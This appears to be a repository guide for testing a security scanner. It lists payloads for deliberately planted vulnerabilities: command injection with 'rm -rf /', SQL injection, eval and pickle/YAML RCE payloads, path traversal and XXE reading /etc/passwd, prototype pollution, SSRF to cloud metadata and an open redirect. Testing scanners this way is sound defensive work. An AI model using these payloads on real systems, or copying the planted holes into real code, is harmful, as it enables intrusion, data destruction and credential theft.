# Quick Test Guide - Triggering High Exploit-Likelihood Findings

## What to Test

This document provides quick examples of how to trigger each vulnerability to verify the security scan is detecting high exploit-likelihood findings.

## Critical Vulnerabilities (CISA KEV - High Exploit Likelihood)

### 1. Command Injection
**File**: `backend/routes/vulnerable-cisa-kev.js`
**Endpoint**: `POST /api/process-report`
**Risk**: Remote Code Execution
```json
{
  "filename": "test.txt; rm -rf /",
  "format": "pdf"
}
```

### 2. SQL Injection
**File**: `backend/routes/vulnerable-cisa-kev.js`
**Endpoint**: `POST /api/search-users`
**Risk**: Database Compromise
```json
{
  "searchTerm": "admin' OR '1'='1",
  "sortBy": "id"
}
```

### 3. eval() - Arbitrary Code Execution
**File**: `backend/routes/vulnerable-cisa-kev.js`
**Endpoint**: `POST /api/evaluate-expression`
**Risk**: Remote Code Execution
```json
{
  "expression": "require('child_process').exec('id')"
}
```

### 4. Path Traversal
**File**: `backend/routes/vulnerable-cisa-kev.js`
**Endpoint**: `GET /api/read-file/:filepath`
**Risk**: Unauthorized File Access
```
GET /api/read-file/../../../../etc/passwd
```

### 5. XXE (XML External Entity) Injection
**File**: `backend/routes/xxe-prototype-pollution.js`
**Endpoint**: `POST /api/parse-xml`
**Risk**: Information Disclosure, SSRF
```json
{
  "xmlData": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><root>&xxe;</root>"
}
```

### 6. Prototype Pollution
**File**: `backend/routes/xxe-prototype-pollution.js`
**Endpoint**: `POST /api/merge-config`
**Risk**: Privilege Escalation, RCE
```json
{
  "config": {
    "__proto__": {
      "isAdmin": true,
      "role": "admin"
    }
  }
}
```

### 7. IDOR (Insecure Direct Object Reference)
**File**: `backend/routes/vulnerable-cisa-kev.js`
**Endpoint**: `GET /api/user-data/:userId`
**Risk**: Unauthorized Access to Sensitive Data
```
GET /api/user-data/999
GET /api/user-data/1
GET /api/user-data/2
```

## Python Vulnerabilities

### 8. Pickle Deserialization (RCE)
**File**: `scripts/vulnerable-exploit-test.py`
**Function**: `load_pickle_vulnerable()`
**Risk**: Remote Code Execution
```python
import pickle
import os

# Create malicious pickle payload
class RCE:
    def __reduce__(self):
        return (os.system, ('id',))

payload = pickle.dumps(RCE())
# Send payload to vulnerable function
```

### 9. YAML Deserialization (RCE)
**File**: `scripts/vulnerable-exploit-test.py`
**Function**: `load_yaml_vulnerable()`
**Risk**: Remote Code Execution
```python
yaml_payload = "!!python/object/apply:os.system ['id']"
# Send to vulnerable function
```

### 10. Command Injection (Python)
**File**: `scripts/vulnerable-exploit-test.py`
**Function**: `process_file_vulnerable()`
**Risk**: Remote Code Execution
```python
process_file_vulnerable("test.txt; whoami", "pdf")
```

## High Priority Vulnerabilities

### 11. Hardcoded Credentials
**Files**: 
- `backend/routes/vulnerable-cisa-kev.js`
- `scripts/vulnerable-exploit-test.py`
**Risk**: Credential Exposure
```
AWS_SECRET_KEY = 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'
DATABASE_PASSWORD = 'prod_database_password_2024!'
API_SECRET_KEY = 'sk_live_51234567890abcdefghijklmnopqrst'
```

### 12. Open Redirect
**File**: `backend/routes/vulnerable-dependencies.js`
**Endpoint**: `GET /api/redirect`
**Risk**: Phishing, Malware Distribution
```
GET /api/redirect?url=https://malicious.com
```

### 13. Insecure Cookies
**File**: `backend/routes/vulnerable-dependencies.js`
**Endpoint**: `POST /api/login-insecure`
**Risk**: Session Hijacking
```json
{
  "username": "user",
  "password": "pass"
}
```

### 14. Weak Random Token Generation
**Files**: 
- `backend/routes/vulnerable-cisa-kev.js`
- `scripts/vulnerable-exploit-test.py`
**Endpoint**: `POST /api/generate-token`
**Risk**: Predictable Tokens, Security Bypass

### 15. SSRF (Server-Side Request Forgery)
**File**: `scripts/vulnerable-exploit-test.py`
**Function**: `fetch_url_vulnerable()`
**Risk**: Internal Network Access
```python
fetch_url_vulnerable("http://169.254.169.254/latest/meta-data/")  # AWS metadata
```

## Scan Expectations

When running the security scan, you should see:

✅ **Detected Vulnerabilities:**
- 7+ CRITICAL findings
- 8+ HIGH findings
- 2+ MEDIUM-HIGH findings
- Multiple CISA KEV catalog matches
- High reachability scores

✅ **Expected Scan Result:**
- **If feature ON**: FAIL ❌ (blocks merge)
- **If feature OFF**: PASS ⚠️ (advisory only)

## Files to Scan

The security scanner should analyze these files:
1. `backend/routes/vulnerable-cisa-kev.js` (5.9 KB)
2. `backend/routes/xxe-prototype-pollution.js` (5.4 KB)
3. `backend/routes/vulnerable-dependencies.js` (4.5 KB)
4. `scripts/vulnerable-exploit-test.py` (5.7 KB)

## Verification Checklist

- [ ] Scan detects Command Injection vulnerabilities
- [ ] Scan detects SQL Injection vulnerabilities
- [ ] Scan detects eval() usage with user input
- [ ] Scan detects hardcoded credentials
- [ ] Scan detects XXE injection risk
- [ ] Scan detects Prototype Pollution
- [ ] Scan detects Path Traversal
- [ ] Scan detects IDOR vulnerability
- [ ] Scan identifies CISA KEV catalog matches
- [ ] Scan reports HIGH exploit likelihood
- [ ] Feature blocks merge when enabled
- [ ] Feature allows merge when disabled

## Cleanup

After testing, remove these files:
```bash
rm backend/routes/vulnerable-cisa-kev.js
rm backend/routes/xxe-prototype-pollution.js
rm backend/routes/vulnerable-dependencies.js
rm scripts/vulnerable-exploit-test.py
rm SECURITY_TEST_GUIDE.md
rm TEST_VULNERABILITIES.md
```
